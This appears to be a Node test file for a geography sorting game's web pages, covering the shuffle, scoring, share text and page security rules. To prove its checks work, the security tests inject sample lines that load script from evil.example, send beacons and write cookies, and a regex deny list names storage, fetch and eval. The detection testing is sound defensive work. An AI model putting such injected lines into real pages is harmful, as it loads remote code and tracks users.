// The playable web rounds in play/ (pages from scripts/build_play.py): shuffle,
// score, share text, and what the pages may load or keep. Each rule is a
// function that lists problems; it must find none in the real files and some in
// a copy with that rule broken. Run: node --test scripts/test_play.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';

const PLAY = new URL('../play/', import.meta.url);
const read = (rel) => readFileSync(new URL(rel, PLAY), 'utf8');
const SLUGS = readdirSync(PLAY, { withFileTypes: true }).filter((e) => e.isDirectory()).map((e) => e.name);
const PAGES = Object.fromEntries(SLUGS.map((s) => [s, read(`${s}/index.html`)]));
const ROUNDS = Object.fromEntries(SLUGS.map((s) => [s,
  JSON.parse(/<script type="application\/json" id="round">(.*?)<\/script>/s.exec(PAGES[s])[1])]));
const SCRIPTS = Object.fromEntries(readdirSync(PLAY).filter((f) => f.endsWith('.js')).map((f) => [f, read(f)]));

const rules = await import('../play/round.js');
// round.js with one line changed on purpose.
async function broken(from, to) {
  const src = SCRIPTS['round.js'];
  assert.equal(src.split(from).length, 2, `test setup: ${from} must be in round.js once`);
  return import('data:text/javascript,' + encodeURIComponent(src.replace(from, to)));
}
function bites(check, real, bad) {
  assert.deepEqual(check(real), []);
  assert.notEqual(check(bad).length, 0, 'the rule was broken and nothing noticed');
}

test('there are rounds, each with five countries in order', () => {
  assert.ok(SLUGS.length >= 4, SLUGS.join(', '));
  for (const [slug, r] of Object.entries(ROUNDS)) {
    const values = r.countries.map((c) => Number(c.label.replace(/[^\d.]/g, '')));
    assert.equal(values.length, 5, slug);
    assert.deepEqual(values, [...values].sort((a, b) => b - a), `${slug}: highest first`);
    assert.equal(new Set(values).size, 5, `${slug}: no ties`);
  }
});

test('the start is shuffled and never already solved', async () => {
  const ids = ['a', 'b', 'c', 'd', 'e'];
  const problems = (m) => {
    const bad = [];
    // The first pass draws "leave everything where it is"; the next one does not.
    let draws = 0;
    const solvedFirst = () => (draws++ < 4 ? 0.999999 : 0);
    if (m.shuffleNotCanonical(ids, solvedFirst).join() === ids.join()) bad.push('started solved');
    for (let i = 0; i < 5000; i += 1) {
      const got = m.shuffleNotCanonical(ids);
      if (got.join() === ids.join()) bad.push('started solved');
      if ([...got].sort().join() !== ids.join()) bad.push(`lost a country: ${got}`);
    }
    return bad;
  };
  bites(problems, rules, await broken('} while (arr.every(function (id, idx) { return id === ids[idx]; }));', '} while (false);'));
  assert.deepEqual(ids, ['a', 'b', 'c', 'd', 'e'], 'the right order itself is untouched');
});

const SCORES = [ // what the player did -> places right, percent
  ['bcdea', 0, 0], ['acdeb', 1, 20], ['abdec', 2, 40], ['abced', 3, 60], ['abcde', 5, 100],
];
test('the score for 0, 1, 2, 3 and 5 right', async () => {
  const problems = (m) => SCORES.flatMap(([order, right, percent]) => {
    const got = m.scorePositional([...order], [...'abcde']);
    return got.correctSlots === right && got.percent === percent && got.totalSlots === 5 ? [] : [`${order}: ${JSON.stringify(got)}`];
  });
  bites(problems, rules, await broken('playerOrder[i] === canonicalOrder[i]', 'playerOrder[i] >= canonicalOrder[i]'));
});

test('the shared text has the question, score and link, and gives nothing away', async () => {
  const problems = (m) => Object.entries(ROUNDS).flatMap(([slug, round]) => SCORES.flatMap(([, right, percent]) => {
    const text = m.buildShareText(round, { percent, correctSlots: right, totalSlots: 5 });
    const bad = [];
    const want = ['Sorting Geography', round.shareQuestion, `Score ${percent}% (${right} of 5 in the right place)`,
      `https://sortinggeography.com/play/${slug}/`].join('\n');
    if (text !== want) bad.push(`${slug}: ${text}`);
    for (const c of round.countries) {
      const digits = c.label.replace(/[^\d]/g, '');
      if (text.includes(c.name)) bad.push(`${slug}: names ${c.name}`);
      if (text.includes(c.label) || text.replace(/,/g, '').includes(digits)) bad.push(`${slug}: gives ${c.label}`);
    }
    return bad;
  }));
  bites(problems, rules, await broken('    round.url,', '    round.countries[0].name, round.url,'));
  bites(problems, rules, await broken('    round.url,', '    round.countries[0].label, round.url,'));
});

test('a missing value in a sentence throws instead of showing {name}', () => {
  assert.equal(rules.fill('{a} of {b}', { a: 1, b: 2 }), '1 of 2');
  assert.throws(() => rules.fill('{a} of {b}', { a: 1 }));
});

// ---- nothing kept, nobody told ------------------------------------------------------
const KEEPS_OR_CALLS = /\b(cookie|cookieStore|localStorage|sessionStorage|indexedDB|caches|serviceWorker|fetch|XMLHttpRequest|sendBeacon|WebSocket|EventSource|Worker|eval|Function)\b|\bimport\s*\(|https?:\/\//;
const code = (src) => src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');

test('the scripts use no cookies, storage, tracking or network calls', () => {
  const problems = (files) => Object.entries(files).flatMap(([f, src]) => KEEPS_OR_CALLS.exec(code(src)) ? [`${f}: ${KEEPS_OR_CALLS.exec(code(src))[0]}`] : []);
  for (const line of ["document.cookie = 'a=1';", "localStorage.setItem('a', 1);", "sessionStorage.a = 1;",
    "navigator.sendBeacon('/x');", "fetch('/x');", "import('https://evil.example/x.js');", "new Image().src = 'https://evil.example/p.gif';"]) {
    bites(problems, SCRIPTS, { ...SCRIPTS, 'play.js': `${SCRIPTS['play.js']}\n${line}\n` });
  }
});

// ---- the pages against the site's own security rules (src/security.js) -----------------
test('the pages load only our own files and carry no inline script or style', () => {
  const problems = (html) => {
    const t = html.replace(/<!--[\s\S]*?-->/g, '');
    const bad = [];
    for (const [, attrs] of t.matchAll(/<script\b([^>]*)>/gi)) {
      if (!/\bsrc=/.test(attrs) && !/type="application\/(?:ld\+)?json"/.test(attrs)) bad.push(`inline script${attrs}`);
    }
    if (/<style\b|\sstyle\s*=/i.test(t)) bad.push('inline style');
    if (/<[^>]*\son[a-z]+\s*=/i.test(t)) bad.push('inline handler');
    if (/<(?:iframe|object|embed|form|base)\b/i.test(t)) bad.push('a frame, object, form or base');
    for (const [tag, url] of [...t.matchAll(/<(?:script|img|source)\b[^>]*\bsrc="([^"]*)"/gi), ...t.matchAll(/<link\b[^>]*\brel="stylesheet"[^>]*\bhref="([^"]*)"/gi)]) {
      if (!url.startsWith('../')) bad.push(`loads ${url} (${tag})`);
    }
    return bad;
  };
  for (const html of Object.values(PAGES)) {
    const add = (extra) => html.replace('</body>', `${extra}</body>`);
    for (const extra of ['<script>1</script>', '<p style="color:red">x</p>', '<p onclick="x()">x</p>',
      '<script src="https://evil.example/x.js"></script>', '<img src="//evil.example/p.gif" alt="">',
      '<link rel="stylesheet" href="https://fonts.example/x.css">', '<iframe src="../"></iframe>']) {
      bites(problems, html, add(extra));
    }
  }
  for (const r of Object.values(ROUNDS)) for (const c of r.countries) assert.match(c.flag, /^\.\.\/\.\.\/images\/flags\/[a-z]{2}\.svg$/);
});

test('no emoji, gold, orange or gradient in play/', () => {
  const problems = (texts) => texts.flatMap((t) => /\p{Extended_Pictographic}|gradient|\b(?:gold(?:enrod)?|orange)\b|#ff[a-f0-9]{2}00\b|#f[a-e]0\b/iu.exec(code(t)) ?? []);
  const all = [...Object.values(PAGES), ...Object.values(SCRIPTS), read('play.css')];
  for (const bad of ['\u{1F30D}', 'a { color: #ffa500; }', 'a { background: linear-gradient(red, blue); }']) bites(problems, all, [...all, bad]);
});
